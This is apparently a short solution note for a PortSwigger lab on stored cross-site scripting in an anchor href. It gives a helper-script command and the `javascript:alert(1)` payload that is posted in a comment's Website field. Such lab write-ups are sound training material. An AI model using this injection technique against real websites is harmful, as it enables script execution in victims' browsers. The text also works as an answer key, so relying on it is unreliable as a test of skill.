# Stored XSS into anchor href attribute with double quotes HTML-encoded

https://portswigger.net/web-security/cross-site-scripting/contexts/lab-href-attribute-double-quotes-html-encoded

## Exploit

1. `python -m lib.xss.fire <lab-url> --context href --param website --form-view '/post?postId=1' --form-field name=clickme --form-field email=x@x.com --form-field comment=x --click 'text=clickme'`
2. The script posts a comment with `javascript:alert(1)` in the Website field; open any post page in the lab browser and click the comment author's name to fire.
